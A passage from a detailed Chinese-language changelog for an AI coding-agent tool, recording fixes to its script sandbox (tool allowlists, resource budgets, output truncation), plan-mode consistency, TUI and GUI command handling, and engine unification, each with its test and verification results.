  失效；残留值还会静默收窄主代理后续的脚本。
  - **另查出一处活的功能缺陷**：旧代码判空判的是**追加黑板工具之后**的 `effective`
    （恒非空），`None` 分支永远走不到 —— 于是 `allowed_tools: None` 的 **General
    子代理**（`impl_status.rs` 的「通用子代理」）其脚本被收窄成「只能用黑板两个
    工具」，与注释声称的「None 意为不限制」相反。
  - **修法**：改为**调用作用域**传入（`script::bridge::with_caller_allowlist`，
    task-local），`is_tool_allowed` 读作用域值；**删除** `ToolContext` 上的共享字段
    与全部 11 处初始化。白名单唯一消费点在宿主 `run_pending_calls`（与调用方同一
    task，rhai 求值在 `spawn_blocking` 里但判定不在其中），故 task-local 可见。
    `None` 语义按 `config.allowed_tools` 判定，不再误收窄。
  - **测试**：3 条既有隔离用例改用作用域 API，新增 3 条——「作用域结束后不残留」、
    「并行只读/通用子代理各持白名单、50 轮 yield 交错互不覆盖」，以及**端到端**
    一条：白名单作用域穿过 execute → dispatch → execute_script → `run_pending_calls`
    整条链真的约束到嵌套 `invoke`（只测 `is_tool_allowed` 不够——链上任何一处换成
    `tokio::spawn` 就会丢掉 task-local，这正是 §9.49「接线了但没验证下游」的教训）。
- **S3 store 全局单文件 → 按项目隔离**。旧路径 `~/.sinocode/script_store.json`
  跨项目跨会话共享一张表，同名键互相覆盖，`commit` 整表写回会让多进程互相清空。
  改为 `~/.sinocode/script_store/<项目指纹>.json`，指纹取路径归一（分隔符统一、
  去尾斜杠、Windows 忽略大小写）后的 **SHA-256 前 8 字节**——用 SHA-256 而非
  `DefaultHasher`，因为文件名必须跨工具链版本稳定。新增 2 条测试（归一化与指纹
  稳定性、不同项目落不同文件且不退回全局单文件）。
  - **如实登记的剩余边界**：**同一项目内的会话级隔离仍未实现**（需把会话身份带进
    执行器并按会话选 store，GUI 全局只有一个 executor；pi 的做法是把 storeWrites
    交回调用方写进会话事件流）；持久化仍只在 CLI/GUI 启用（S5）；旧全局文件不再
    读取，不做迁移（store 存的是可再生的脚本中间产物）。
- **文档更正（把假承诺改成事实）**：`README.md` 三处——「与模型直调完全相同的
  权限/审批入口，不存在旁路」、`store` 是「会话级」、持久化路径；
  `docs/plan-script-tool.md` §4.4/§4.5 与 store 结构图加更正块，并顺带登记
  S4/S6/S7 的已知边界（看门狗只停等待、`full_path` 从未实现、每趟重置操作额度）。
- **本批未修（如实登记，属另一档）**：S4 看门狗只停等待不停线程、S5 持久化只接
  2/5 入口、S6「完整内容可用 read_tool_result 读取」是假承诺、S7 资源预算每趟重置、
  S8 文档矛盾与死 API；以及与 pi 的两项实质差距（从 JSON Schema 生成工具声明、
  脚本路径复用 `format_tool_suggestion` 做近似名建议）。
  → **S4–S8 已在同日的 §9.55 全部修完**；两项实质差距仍未做。

### 修复：`script` 沙箱的资源预算、假承诺与文档矛盾（§9.55，审计 S4–S8）

承 §9.54 的审计，把当时登记为「另一档」的五项做完。五项都有可举证的落点，
其中 S4 做了变异测试确认用例真红。

- **S4 看门狗超时只停等待、不停线程**。`tokio::time::timeout` 到时只是 drop
  `JoinHandle`，`spawn_blocking` 与内层 16MiB 脚本线程继续跑（Rust 无法强杀线程）。
  放大因素是 `grep_lines`：它进入 `scan_lines_blocking` 后 rhai 的 `on_progress`
  再也触发不到，**只有 200 万行的行数上限、没有时间上限**，于是「已超时」的脚本
  仍会在后台把整份文件扫完，反复超时则线程堆积。
  修法：新增 `ScriptTools::with_deadline`，宿主把整次调用的总 deadline 传进去；
  扫描回调逐行自查，超时即提前退出，并在返回 map 新增 `timed_out`——与行数上限
  导致的 `stopped_early` **分开报**，否则模型会把部分统计当总数。
  `host.rs` 那句「避免占死 blocking 线程」的注释改为如实说明「只放弃等待」。
  收尾窗口（`OUTPUT_FINALIZE_GRACE`）本就定义为「纯计算 + 输出，不含工具执行」，
  故该窗口内 `grep_lines` 回报 `timed_out` 与既有语义一致。
- **S5 持久化只接了 2/5 入口**。补上 headless（`create_headless_executor`，rpc 经
  `AgentCore::assemble` 复用同一函数）与 server（`main.rs`）两处
  `enable_script_store_persistence()`。`provider_factory` / `subagent_worker`
  **故意不接**：并行 worker 共享同一项目文件会整表写回互相清空，比纯内存更糟。
  测试夹具同样不接（会污染开发者真实 store）。
- **S6「超限全文落盘回路径」从未实现，却给模型假承诺**。`CallOutcome.full_path` /
  `ScriptOutcome.full_path` 全仓只有 `None` 赋值，而截断文案写着「完整内容可用
  `read_tool_result` 读取」——agent 暂存的就是 `finalize_output` 的产物（已截断文本），
  读回来还是同一份，中间字节从未进入任何存储。修法：删两个死字段与两处 `None`
  赋值、去掉那条 `is_none()` 断言；文案改为「省略 N 字节；超出输出预算，中间内容
  已丢弃」；工具描述补一句「请在脚本内先聚合再输出」。
  `MARKER_OVERHEAD = 32` **不动**：调大会让小额度场景退化成纯截断，破坏既有
  head/tail 用例（`max_output_bytes: 200` 要求首尾都保留）。
- **S7 操作额度被趟数放大**。`max_operations = 100 万` 是**每趟**额度，而宿主每趟
  新建 Engine，`MAX_PASSES = 33` → 最坏 3300 万操作，模型只看到一次 `script` 调用。
  修法：`ScriptLimits` 新增 `max_total_operations`（默认 800 万 = 8 趟量）与
  `ops_used: Arc<AtomicU64>`；`Clone` 共享计数器，宿主每趟 `limits.clone()` 即自动
  累计。`on_progress` 用 `last.swap(ops)` 求增量（rhai 每趟从 0 重计数，故
  `ops < prev` 时增量取 `ops`），超总量返回新 token。顺带把 `Timeout(0)` /
  `OperationLimit(0)` 这两个「上限 0」的误导文案改成真实上限。
- **S8 文档/代码矛盾 + 死 API**。「`std::fs::read` 是编译期错误」→ 求值期
  （rhai 编译只查语法，函数解析在求值时）；`tools.call` → `tools.invoke`（含一条
  **模型可见**的错误文案）、`tools.read_lines` → `tools.grep_lines`（该 API 从未存在）。
  删除零调用者的 `into_engine` / `duration_ms` / `bridge_error`（含 `script/mod.rs`
  对 `duration_ms` 的再导出）。
- **审计自身的两处更正（本轮实测推翻原结论）**：
  1. **`eval` / `validate` 不是死代码**。审计初稿把它们列进待删清单，实测
     `engine_tests.rs` 有 12 处 `.eval(` 与 2 处 `.validate(`——它们是测试专用入口，
     删掉等于削掉沙箱封闭性与资源上限的覆盖。真正零调用者的只有上面三个函数。
  2. **`ops_used` 不能设为私有字段**。Rust 的结构体更新语法
     （`ScriptLimits { timeout_ms, ..limits.clone() }`）要求**所有**字段可见，
     私有字段会让全仓 16 处字面量报 `E0451`。故该字段与其他字段一样 `pub`，
     并在文档里写明它是记账状态而非旋钮。
- **新增测试 7 项**（script 模块 131 → 138）：S4 三项（已过期 deadline 必停扫 /
  预算充足行为不变 / 未注入 deadline 的调用方不受影响）、S6 一项（省略标记不得
  指向取不回内容的工具）、S7 三项（累计上限独立于单趟上限 / 跨趟继续累计 /
  **自校准**：先实测单趟用量，再把总预算设成「1.5 趟」，第一趟必过第二趟必挂——
  若额度仍是每趟独立则第二趟不会被拦，断言因此能区分两种实现）。
  S5 是入口接线（核对调用点，不加会污染真实 store 的测试）、S8 是删代码与改文档，
  两者由 `cargo check --workspace --all-targets` 无 unused 告警兜住。
- **S4 的变异测试**：把 `expired()` 临时改成恒 `false`，
  `grep_lines_stops_when_budget_already_expired` 实测变红
  （`left: Some(false), right: Some(true)`），确认用例不是「写完就绿」。
  用**已过期**的时刻而非 sleep 构造，判定与机器快慢无关。
- **文档同步**：`README.md` 的 store 入口清单（五入口全启用 + 子代理故意不接）、
  `grep_lines` 的 `timed_out` 语义、累计操作额度、输出不可恢复；
  `docs/plan-script-tool.md` §4.2 加「设计期草名 vs 实际注册名」对照、§4.3/§4.4/§4.5
  的 S4–S8 更正块、新增第十二轮实施记录；
  `docs/pi-benchmark-deep-dive-2026-10-24.md` 第五批状态横幅与 S4–S8 逐条修法。

### 验证

数字为 §9.55（S4–S8）落地后**重跑完整质量门**的结果（括号内是 §9.53 那次）。

- `cargo test -p sinocode-tools --lib` **699 通过 / 0 失败**（1 ignored；684 → +15：
  §9.54 八项 + §9.55 七项）。`script` 模块单独跑 **138 通过 / 0 失败**（131 → +7）。
- `cargo test --workspace --no-fail-fast`：**本轮改动全绿，唯一失败来自同事在途文件**。
  core **2395** / cli **463 通过 + 1 失败** / gui 72 / models 381 / plugins 256 /
  sandbox 92 / server 42 / tools 699 / watchdog 3，全部集成测试目标通过。
  **失败项**：`pixel_logo::tests::logo_is_horizontally_and_vertically_symmetric`。
  `crates/sinocode-cli/src/pixel_logo.rs` 是**同事本轮新增的未跟踪文件**（同时改了
  `cli/src/main.rs` 与 `cli/src/tui/render.rs`），不在本轮 39 个改动文件内，
  **只报告不代改**；发布前须等该项转绿。
  排除该模块后 `cargo test -p sinocode-cli --bins -- --skip pixel_logo`
  **460 通过 / 0 失败**（4 filtered out）——与本轮改动前的 cli 基线逐数一致，
  确认本轮对 cli 零回归。
- `cargo clippy --workspace --all-targets`：**0 error**，61 条告警。逐文件枚举核对，
  **本轮 39 个文件新增告警为零**（tools 仅 `mcp/mod.rs:978` 一条存量；core 16 条存量；
  其余落在 `task/*`、`session_store/mod.rs`、`tui/render.rs`、`alloc_guard.rs`、
  `slash.rs`、`persistent_memory.rs`、`run_loop.rs` 等非本轮文件）。
- `cargo fmt --all -- --check`：本轮改动文件全部合规（`script/engine.rs` 用
  `rustfmt --edition 2021` 单文件格式化，未动他人文件）。仓库仅剩两处**非本轮改动**
  的存量差异：`core/tests/integration/plan_mode_consistency.rs:126` 与同事新增的
  `cli/src/pixel_logo.rs:204`，均未顺手改。
- 前端 `npm run typecheck` **0 错误**；`npm run test` **468 通过 / 1 跳过**
  （36 文件通过 / 1 跳过）；`npm run build` 通过（vite 34.22s）。
- `pwsh scripts/check-file-sizes.ps1`：653 文件 / 14 预警 / **0 超限**。
- `cargo run -p sinocode-evals --example run_offline`：**12 例全绿**
  （`target/evals-report.json`：total 12 / passed 12 / failed 0 / success_rate 1.0）；
  `cargo test -p sinocode-evals` harness **5 通过 / 0 失败**。
- **构建产物 corruption 的排除**：本轮中途 `cargo test --workspace` 曾报
  `undefined reference to anon.…llvm…`（core）与 `sinocode_gui_lib::alloc_guard::FREED`
  （gui）链接错误。逐包 `--no-run` 均成功，判定为**先前中断构建留下的增量产物损坏**，
  非代码问题；`cargo clean -p sinocode-core -p sinocode-gui`（清掉 33.6GiB）后重跑全绿。
  `.rsrc merge failure: multiple non-default manifests` 是已知**非致命**噪音。
- **测试有效性（不是「写完就绿」）**：
  - S4 做**变异测试**：把 `expired()` 临时改成恒 `false`，
    `grep_lines_stops_when_budget_already_expired` 实测变红
    （`left: Some(false), right: Some(true)`）；用已过期时刻而非 sleep，判定与机器快慢无关。
  - S7 用**自校准**用例：先实测单趟操作数，再把总预算设成「1.5 趟」，
    第一趟必过、第二趟必挂——若额度仍是每趟独立，第二趟不会被拦，断言因此能区分两种实现。
  - S1（§9.54）先补红测试实证修复前真把文件写了出来；§9.53 的容量上限测试当场抓出
    实现 bug（`total_messages` 151 ≠ 150）。
- **发布状态**：本轮**暂不发布**。用户指示等两小时（同事正在改同一工作树），
  已建本地一次性定时任务在 2026-11-13 01:10(+08:00) 续跑：届时**重跑完整质量门**，
  全绿才走 `scripts/publish.ps1`；若同事的 `pixel_logo` 测试仍红则停下报告，不发布。

## [1.0.569] — 2026-11-11（待发布）

### 修复：GUI 斜杠命令被当成普通指令排队；会话随机名认不出任务（§9.48）

三个用户实测问题，根因各不相同：

- **GUI 输入 `/命令` 回车后进入「指令排队」而不是执行**（`commands/chat.rs`、
  `hooks/useAgent.ts`）：本地执行的斜杠命令在后端同步处理完就 `return`，**不发
  `done` 事件**，而前端 `system` 事件分支只 push 不复位运行态——于是第一条命令
  执行完后 `isRunning` 永远停在 `true`，下一条输入（含另一个 `/` 命令）撞上
  `handleSend` 的「运行中 → 进排队队列」分支。修法：12 处本地命令返回统一带
  `slash:<id>` 标记，前端据此立刻复位 `isRunning`（与既有 `queued:N` 标记同构）。
  另外排队条上的「插话」对 `/` 开头的条目禁用——插话走 `queue_user_steer`，会把
  `/resume` 当纯文本注入运行中的 Agent，模型只能照字面回应。Agent 真在推理时
  命令仍等本轮结束，但保证按命令执行、不会被当文本插话。
- **TUI `/resume` 会话列表标题只显示 14 个中文字符**（`tui/render.rs`）：截断按
  显示宽度算，旧值 28 列 = 14 个中文，认不出要恢复哪个会话。改为 40 列（20 个
  中文 / 40 个英文，即 +6 中文 +12 英文）；整行 81 列仍在 90 列模态框内，无需
  加宽框体。REPL 内联选择器按**字符**截断（34 字），本来就不缺字，未改。
- **会话名是「热情-海豚-82f868」这类随机名，看不出是哪个任务**
  （`memorable_name.rs`、`session_store/mod.rs`、`gui/src-tauri/src/lib.rs`）：
  随机名此前只在 `title` 为 `None` 时生成，之后永不更新。现在落盘入口
  （`save_data_locked`，GUI/TUI/REPL 共用）在标题仍是随机名或为空时，改用
  **首条真实用户请求**的摘要（单行化、48 字符上限）。新增 `is_memorable_name`
  识别随机名（含冲突变体 `{形容词}-{动物}-{6hex}-{4hex}`），用户 `/name`、
  `/save <标题>` 命名过的标题一律不覆盖。派生时跳过三类不算用户请求的消息：
  只承载注入上下文的空消息、一句「继续」的续跑提示（否则会被
  `is_continuation_session_title` 从列表里过滤掉）、以及本地执行的斜杠命令
  （`/resume`、`/save`；提示词类如 `/review xxx` 仍算请求，保留）。
  存量会话由新增的 `SessionStore::backfill_auto_titles()` 在 GUI 启动后台维护
  任务里补齐（排在超大文件压缩之后，只挑标题仍是随机名且有正文的会话）。
- **回归测试**：`memorable_name` 新增 2 项（随机名/冲突变体识别、用户标题不误判）；
  `session_store` 新增 4 项（首条请求派生跳过非请求、落盘改名且不覆盖用户命名、
  空会话仍回落随机名、启动回填只改随机名且幂等）。
- **验证**：`cargo test -p sinocode-core --lib` 2386 通过、`cargo test
  -p sinocode-cli --bins` 459 通过；`cargo check -p sinocode-cli -p sinocode-gui
  --all-targets` 通过；GUI 前端 `npm run build`（tsc + vite）通过。GUI 交互需人工
  验收（本机 WebView2 外部参数导致 CDP/UIA 不可用）。

### 修复：计划模式三套机制真相源分裂，各入口装配点统一派生（§9.47）

「构建模式 / 计划模式」此前被拆成三套互不相认的机制：**A** = `AgentMode` 5 态
状态机（工具白名单）、**B** = `AgentLoopConfig.plan_mode`（引擎侧：提示词注入 /
批次拦截 / 计划写盘）、**C** = `ToolContext.plan_mode`（工具执行层：按风险拦高风险
工具）。三套内部实现各自正确，问题出在**各入口装配时没让 B、C 跟随当前模式**，
导致「状态栏显示 Plan、工具层却放行写」这类自相矛盾的反馈。

本次不改 core，只在装配点让 B/C 由同一个 plan 开关派生，A 保持正交（5 态白名单
语义不变），是最小且可撤销的收敛：

- **Server**（`handlers/chat.rs`）：装配时以会话级 `SessionConfig.plan_mode` 覆盖
  全局默认值派生 B——此前全局 `config.agent.plan_mode` 直接覆盖会话值，会话级
  设置是死字段；每轮用 `clone_shared_with_fresh_token()` 派生独立 executor 并替换
  `plan_mode` 的整个 `Arc` 派生 C，避免多会话共享 `state.executor` 时互相串扰。
- **Server 会话创建**（`handlers/session.rs`、`types.rs`）：`CreateSessionRequest.plan_mode`
  改为 `Option<bool>`，区分「未指定」与「显式关闭」；缺省时回落全局
  `config.agent.plan_mode`。否则全局默认开启 plan_mode 会被新建会话的 serde 默认
  `false` 静默覆盖。新增回归测试 `test_create_session_plan_mode_falls_back_to_global_default`。
- **TUI**（`tui.rs`）：`toggle_plan_mode` 同步写 B（`self.config.agent.plan_mode`），
  `run_tui` 启动装配前把初值对齐到 `app.plan_mode`，保证首轮 B/C 同源——此前只写
  C（工具层），切换后引擎仍按启动时的旧值跑。
- **GUI**（`commands/chat.rs`、`config.rs`、`state.rs`）：`send_message` 装配口按本轮
  `agent_config.plan_mode` 校准共享 `Arc<RwLock<bool>>`；设置页 `set_config` 的
  `plan_mode` 分支写入后同步 C；`ToolContext.plan_mode` 启动初值改为跟随配置（此前
  恒为 `false`）。
- **注释与文案**（`commands/slash.rs`）：原注释称「`config.agent.plan_mode` 执行链
  都不读，写它只是让设置页的勾动一下」——与事实相反（执行链确实读取）。改为说明
  A 与 B/C 正交、`/plan` 刻意不联动 B/C 的原因（GUI 没有计划批准出口，联动会把
  用户卡在「写盘计划 → 等待批准」）。`plan_notice` 文案不再指向设置页，对应测试
  断言前提同步修正。
- **回归测试**（`tests/integration/plan_mode_consistency.rs` 新增 3 项）：锁定
  「同一 plan 开关下 A/B/C 对写工具的判定必须一致」，并验证 C 的开关是共享
  `Arc<RwLock>`、支持运行时热切换（这是设置页与 TUI 切换能热同步、无需重建引擎的前提）。
- **验证**：`cargo test -p sinocode-core --test integration` 62 通过；`cargo check`
  CLI / Server / GUI 三 crate 通过；`cargo test -p sinocode-gui --lib plan_notice`
  与 server 新增回归测试均通过。

## [1.0.568] — 2026-11-10（待发布）

### 新增：TUI `/todolist` 只读查看 todo_write 任务清单（§9.46）

引擎归一（v1.0.566）后 TUI 走 core `build_engine` + `run_turn`，每次
`todo_write` 成功后 core 都会发 `AgentStreamEvent::TaskSteps`，GUI 有 toast
勾选清单、REPL 有 `✅/⬜` 进度栏，唯独 TUI 在 `engine_adapter.rs` 把它归进
`_ => {}` 静默丢弃——成了唯一「算了 todo 却没地方看」的前端。

- **接通数据流，零副作用**：`engine_adapter.rs` 新增 `TaskSteps` → `AppEvent::TaskSteps`
  映射；`App` 新增 `task_steps` / `task_current` 只读快照字段，事件处理只赋值
  这两个字段——不进 `App.messages`、不触发推理、不打断当前生成。core 发空
  `steps`（新任务/清空）表示重置，照单全收；`/clear`、`/new`、`/resume`、
  `/rewind` 恢复路径同步清快照，避免显示上一会话残留清单。
- **新增只读 `/todolist`（别名 `/todo`）**：登记为 `CommandKind::Local`，
  `commands.rs::todo_text()` 按 GUI/REPL 同一口径渲染 `[x]` 已完成、`[ ]`
  未完成、进行中标注与 `N/M 已完成`，空态给出提示。命令文本不进模型上下文、
  不构造提示词、不调 `submit_message`、不读写会话文件——查看动作不影响工作进程。
- **跨端命名坑（特意处理）**：规范名不用 `todo`：core 旧枚举把 `"todo"` 解析成
  `/tasks` 的别名，而 GUI `gui_executable()` 靠「旧枚举是否认识这个名字」决定
  要不要把命令列进 `/help` 与补全下拉——用 `todo` 会让 GUI 未接入的命令混进
  下拉（按下无路由）。`todolist` 旧枚举不认识，GUI 自动挡在下拉外；TUI 里
  `/todolist` 与 `/todo` 都能命中（TUI 先查目录再回退旧枚举）。同时避开
  `/tasks` 已占用的 `todos` 与 `/status` 的别名 `progress`。
- **回归测试**（`tui/tests.rs` 3 项）：目录登记为 Local + 命名不与旧枚举/GUI
  冲突；快照渲染勾选且不产生任何 user 消息（零打扰模型）；空态与重置事件清快照。
- **验证**：`cargo check -p sinocode-cli --tests` 通过；`cargo test -p sinocode-cli
  --bin sinocode` 459 通过（+3 项）；GUI `commands::slash` 20 项通过（含
  「GUI 未接入命令不进 /help」与「下拉命令均可执行」，确认 `/todolist` 未漏进
  GUI）；目录一致性测试（Local 必有分发 arm、无重名/别名）全绿。

## [1.0.567] — 2026-11-10（待发布）

### 修复：TUI 在旧版 Windows 控制台启动崩溃（§9.45）

**症状**：TUI 模式启动、按交互提示输入 `Y`（可信沙箱确认）后程序异常退出，报
`Keyboard progressive enhancement not implemented for the legacy Windows API.`

**根因**（本机最小复现确认）：crossterm 0.28 的 `PushKeyboardEnhancementFlags` /
`PopKeyboardEnhancementFlags` 在 Windows 上把 `Command::is_ansi_code_supported()`
硬编码为 `false`，`execute_winapi()` **无条件**返回 `ErrorKind::Unsupported` 的上述错误。
`TerminalGuard::init()` 原先把它和 `EnterAlternateScreen` / `EnableBracketedPaste` /
`EnableMouseCapture` 塞进同一个 `execute!(...)?`：旧版 Windows 控制台（conhost、
部分 GitBash / 未启用 `ENABLE_VIRTUAL_TERMINAL_PROCESSING` 且 `TERM` 缺失）下这条
**本该可选**的 kitty 协议协商让 `init()` 返回 `Err`，`run_tui` 直接退出。该缺陷由
`cd680dee`（v1.0.565 Pi 第二/三批 Shift+Enter kitty 协议协商）引入，与引擎归一无关。

- **修复**（`tui.rs`）：抽出 `KBD_PUSH_ANSI` / `KBD_POP_ANSI` 原生序列
  （`\x1b[>1u` / `\x1b[<1u`，与 crossterm `write_ansi` 字节完全一致）+
  `write_keyboard_ansi(writer, bytes)` best-effort 写入内核。`init` / `resume_terminal` /
  `suspend_terminal` / `Drop` / panic hook 五处全部把 keyboard flag 从 `execute!(...)?`
  里拆出来单独写，写失败只记 debug 日志、绝不向上抛；备屏/粘贴/鼠标/raw 模式等
  **必需**命令仍走 `execute!?` 且顺序不变。现代终端照常启用 Shift+Enter 区分，
  老终端忽略未知序列，两者都无副作用。
- **回归测试**（`tui/tests.rs` 3 项）：`FailingWriter` 模拟旧控制台，钉住
  「`Unsupported` 错误被吞掉、不 panic」；ANSI 字节与 crossterm 对齐；成功写入时
  序列原样送达。本机 `cargo run --example terminal_probe` 复现：修复前
  `init() full execute! => Err(...)`，修复后必需命令序列 `Ok`。
- **验证**：`cargo fmt --all --check` 干净；`cargo clippy -p sinocode-cli --all-targets`
  零 error、新增文件零告警；`cargo test -p sinocode-cli --bin sinocode` 456 通过
  （+3 项回归）/ 全 workspace `--lib --bins` 全绿；体积棘轮 652 文件 / 0 超限。

## [1.0.566] — 2026-11-09（待发布）

### 引擎归一 B0–B5：五条执行路径收编 core AgentLoop（§9.42–§9.44）

架构级改造：**GUI / REPL / TUI / Server / headless 全部共用 `build_engine` + `run_turn` 同一条 FSM**。此前只有 GUI 接了 `set_router`/`set_hook_manager`，其余四端漏接或各自手写循环，hooks（Gate deny/modify）与 ModelRouter failover 只在 GUI 生效（见 `performance-analysis.md` §10 生效矩阵、§9.38 口径纠正）。按用户决策分 B0–B3 → B4 → B5 三批落地，随后对全部提交做了**全量回头复查并修复 15 处缺陷**。

#### 落地内容

- **B0 · core 唯一装配口**：新增 `sinocode-core/src/agent/builder.rs`——`EngineSpec` + `build_engine()` 在 `AgentLoop::new` 之后**无条件第一步**注入 `ModelRouter` + `HookManager`（构造不变量）；`fork_router()` 收编 GUI 手抄的路由复制；`apply_prepare_request_gate()` 抽出 Gate deny/modify 判定；`gated_lightweight_chat` / `_stream` / `gated_direct_chat` 给一次性调用补 Gate + failover。`run_turn(&mut self)`（`run_inner` 改借 `&mut self`、9 处 `mem::take`→`clone()`）让长生命周期宿主跑完整 FSM 不重建引擎；`run()` 保留消费式签名给 GUI/evals。新增 `ToolCallDelta`/`MessagesSynced` 事件与 `ApprovedCommand`/`ApprovedSession` 审批变体。
- **B1 · GUI**：`send_message` 路由收编 `fork_router` + hook 自检；`optimize_prompt`/legacy `chat`/`inline_completion`/`inline_edit`/`/recap` 一次性推理全部纳入 Gate 管控（用户决策 2）；`health_check` 与配置页探测保持运维探针语义、不过 Gate（复查修复）；`e2e_test.rs` 补 `set_hook_manager`。
- **B2 · REPL**：四处构造改 `build_engine`；`run_single`→`run_turn`；删 `process_via_simple_loop` 与失败降级路径；`/review`/`/simplify`/`/recap` 走 gated 直连口。
- **B3 · Server**：删手写非流式循环，改 `build_engine` + `run_turn` + 有状态 `SseAdapter`（`ToolCallResult` 精确配对 + FIFO 兜底、审批 Rejected、CancellationToken 断连、错误补空 Done）。白拿 token 级流式、全套 hooks、failover 与 core 压缩管线。
- **B4 · TUI**：删 `run_agent_loop`（669 行）+ `tui/subagent.rs`，新增 `tui/engine_adapter.rs` 把 core 事件翻译成既有 `AppEvent`（**App/渲染层零改动**）；6 路审批→`ApprovalDecision` 回灌；`CancellationToken` 替代 `abort()`；`MessagesSynced` 权威历史回灌 + 压缩归档；`main.rs` 传完整 router + HookManager。`tui.rs` 5,529 → 4,800 行。
- **B5 · headless / rpc / GUI 空闲态压缩**：`headless.rs` 删手写循环，改委托 `build_engine` + `run_turn`，新增 `headless_adapter.rs` 事件泵（保留 `run_turn` 6 参签名、`HeadlessEvent` wire 契约、`TurnState` 跨轮语义，`main.rs`/`rpc_mode.rs` 零改动）；GUI 空闲态 `/compact` 补 `PreCompact`（Gate 生效）/`PostCompact`（Observer）hooks，core `step_compact_with` 同步补 Gate 判定与 `session_id`；`build_engine` 补 `override_model` → `router.user_override` 联动。

#### 全量回头复查修复（B0–B5 三批提交逐 hunk 评审 + 三路并行缺陷审计）

按严重度列出，均在 `crates/`、`gui/` 落地并补回归测试：

1. **[P0] 每轮重复 user 消息**（TUI `submit_message` / Server `chat.rs` 都把本轮 user 消息塞进 `with_messages`，而 core `run_turn` 自行再推一次）→ 模型每轮收到两条相同 prompt、落盘历史永久累积重复。两处改为只传已存历史，Server 落盘前再 `clean_conversation_history` 过滤注入层。
2. **[P0] `run_turn` 复用实例的 FSM 护栏泄漏**（`state.iteration` / `max_iterations_nudge_injected` 等从未在轮次起点归零；旧 `run()` 消费 self 天然归零）→ REPL/rpc/headless 累计迭代达上限后，**此后每个新回合第一轮**即被判「达到最大迭代次数」报废。core `run_inner` 加每轮定向重置（保留累计统计/task_steps/hooks），补 `builder.rs` 回归断言。
3. **[P0] core 注入层污染会话历史**（`step_build_prompt` 把系统层 + `name=="fewshot"` 示例 + nudge 塞进 `self.messages` 并返回）→ TUI 把虚构示例渲染成真实对话、下一轮再灌回、无限膨胀；Server 落盘污染；headless/rpc 跨轮累积。四处统一过滤 `system`/`fewshot`，并去掉首轮 `MessagesSynced` 的伪归档（改为仅 `CompactionPerformed` 后归档）。
4. **[P1] rpc/headless 共享取消令牌被 abort 永久毒化**（`agent.cancellation_token()` 与复用的 `core.executor.context().cancellation_token` 是同一 Arc；cancel 后不可恢复）→ 一次 abort 后该会话**所有后续轮次**立即退出。改为每轮 `clone_shared_with_fresh_token()`（与 GUI `chat.rs` 同款）。
5. **[P1] 事件泵把 `Error`/`Done` 当终止**（core 的 `Error` 在参数纠错/超时兜底后可恢复并继续 FSM，`Done` 之后还有尾事件）→ headless/rpc 丢后续事件、误判失败。改为只认主任务 `done_rx` 为唯一终止信号 + 排空。
6. **[P1] 审批条死键 / 二次审批覆盖**（`ApprovalRequired` 不带 grants → `can_grant/can_persist_allow=false` 所有批准键被禁；第二个审批事件覆盖第一个 oneshot → core 永久停在 `WaitingApproval`）→ 无 grants 时给可用默认值并注入 path/command target；新审批到达前先按拒绝收口旧审批。
7. **[P1] Server 并发工具批次 call_id 错配**（core 先连发 N 个 `ToolCallStarted` 再发结果，单个 `last_call_id` 全挂最后一个）→ 改用 `ToolCallResult`（自带 id）精确配对 + `VecDeque` FIFO 兜底；TUI `ToolExecuted` 兜底同样改 FIFO，修异步工具卡片永久转圈。
8. **[P1] 取消时硬杀任务**（`abort_inference_task` 在 `cancel()` 后又 `JoinHandle::abort()`）→ core 来不及发 `Outcome(aborted)`/`MessagesSynced`/保存部分工具结果。改为 detach 让引擎优雅收尾。
9. **[P2] Gate deny 判定用错谓词**（`results_denial_reason` 只取理由文本，遇 `proceed=false, reason=None` 的 SDK 扩展会漏判）→ 三处统一改 `!results_should_proceed()` + 兜底文案。
10. **[P2] `override_model` 在路由模式下静默失效**（`step_infer` 用 `router.route()` 选模型）→ `build_engine` 同步写 `router.user_override`。
11. **[P2] `health_check` 被 Gate 误拦**（与自身文档/`test_connection` 口径矛盾）→ 改回直连不过 Gate。
12. **[P2] REPL 错误路径历史分叉**（`run_turn` 不再抽空引擎历史；`Err` 分支不同步 `self.messages`，`/save`/`/agent` 会用旧快照反向覆盖）→ 错误分支同步引擎历史。
13. **[P2] REPL `/agent` 按位置删注入 system 消息**（core 返回的历史顺序已变）→ 改按角色/标记过滤。
14. **[P2] PreCompact 是声明的 Gate 却丢弃结果**（core `step_compact_with` 只 `execute_hooks` 不判定）→ deny 时跳过压缩、发可读 Warning、并照常推进 `CompactionComplete` 状态迁移（否则卡死在 Compacting）；`HookContext` 补 `session_id`。
15. **[P2] 审计记录的次要项**：`AgentLoopConfig.permission_mode = "full"` 是死赋值（core 读 executor.context）已删除；`Suggest` 映射 `plan_mode` 仍会执行只读工具，作为刻意接受的语义变化登记；`gated_lightweight_chat_stream` 的 hook `modified_request.model` 被 `route()` 覆盖（低危，已登记边界）。

#### 验证

- `cargo fmt --all --check` 干净；`cargo clippy --workspace --all-targets` 零 error、本批新增文件零告警。
- `cargo test --workspace --lib --bins` **连续三次全绿**：CLI 453（含 8 项 TUI adapter + 4 项 headless adapter + 6 项 rpc 集成）/ core 2380 / GUI 72（含 3 项 compact hook）/ server 41（含 2 项 FIFO 配对）/ tools 381 / models 256 / plugins 92 / sandbox 664 / evals 3 / watchdog 3，**0 失败**。注：首轮遇 `tools::tool_result_store::test_complete_batch_caps_result` 既有共享全局态 flaky（单独重跑通过，第 2/3 次全量均通过），与本次改动无关。
- 体积棘轮 650 文件 / 0 超限（`tui.rs` 4,800 行、`headless.rs` 733 行）。
- 报告锚点按 fmt 后实测复核：§9.42（B0–B3）/ §9.43（B4）/ §9.44（B5 + 全量复查）、§13.7 证据索引、`performance-analysis.md` §10.6 结构性前提。

## [1.0.565] — 2026-11-09

### TUI 对标 Pi：两批增强（§9.33–§9.41）

对照 Pi `D:\develop\pi`（v1.5.0 @ e88525506）全量复查 TUI 后，落地两批共 9 项改进；
实施状态与证据见 `docs/pi-benchmark-deep-dive-2026-10-24.md` 与
`docs/tui-pi-improvement-plan.md`。

**第二批 · 内容渲染与输入（§9.33–§9.37）**

1. **代码块语法高亮**：新增 `syntax_highlight.rs` 轻量 tokenizer（17 种语言 +
   Generic 兜底，单遍状态机、跨行块注释/三引号状态；硬约束「token 拼接与原文
   逐字符相等」由 roundtrip 测试钉死）。TUI 走主题 7 语义色（明暗两套）、REPL 走
   ANSI、管道输出保持纯净，两前端共用同一 tokenizer。
2. **HTML 注释隐藏**：跨行状态机，`<!-- -->` 不再原样打印；代码块内的注释是
   字面内容，保留。
